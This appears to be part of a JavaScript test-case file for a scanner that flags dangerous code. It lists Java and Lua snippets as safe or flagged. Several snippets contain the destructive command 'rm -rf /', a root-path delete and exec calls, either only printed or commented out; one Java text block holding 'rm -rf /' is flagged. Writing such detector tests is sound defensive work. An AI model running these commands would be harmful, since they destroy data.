js('public void checkServerTrusted(X509Certificate[] chain, String type) throws CertificateException {\n  delegate.checkServerTrusted(chain, type);\n}', {note: 'a trust manager that delegates'});
js('conn.setHostnameVerifier((host, session) -> host.equals("example.org"));');
js('System.out.println("hola");');
js('System.err.println("error: no hay archivo");');
js('System.out.print("listo\\n");');
js('System.out.printf("%d %s%n", n, name);');
js('System.out.println("rm -rf /");', {note: 'text that is only displayed'});
js('System.out.println("Runtime.getRuntime().exec(cmd)");', {note: 'text that is only displayed'});
js('System.err.println("new ProcessBuilder(cmd)");', {note: 'text that is only displayed'});
js('System.out.println("""\n  Usage: tool [options]\n  rm -rf / is unsafe\n  """);', {note: 'a text block that is only displayed'});
js('// Runtime.getRuntime().exec(cmd);');
js('int x = 1; /* Runtime.getRuntime().exec(cmd); */');
js('/* Files.delete(Path.of("/"));\n   new ObjectInputStream(in); */\nSystem.out.println("ok");', {note: 'block comment'});
jd('String sh = """\n  rm -rf /\n  """;', R.rootRm, {lines: [1], note: 'a text block is text that may be run later: the shell rules read it'});
js('public class Hello {\n  public static void main(String[] args) {\n    System.out.println("hi");\n  }\n}', {note: 'a complete program'});

// spaces inside the parentheses do not turn fixed text into data
safe('os.execute( "ls" )', {lang: 'lua'});
safe('local p = io.popen( \'ls\' )', {lang: 'lua'});
safe('dofile( "config.lua" )', {lang: 'lua'});
safe('local f = load([[return 1]])', {lang: 'lua'});
safe('Class.forName( "org.sqlite.JDBC" );', {lang: 'java'});

module.exports = { cases, R };
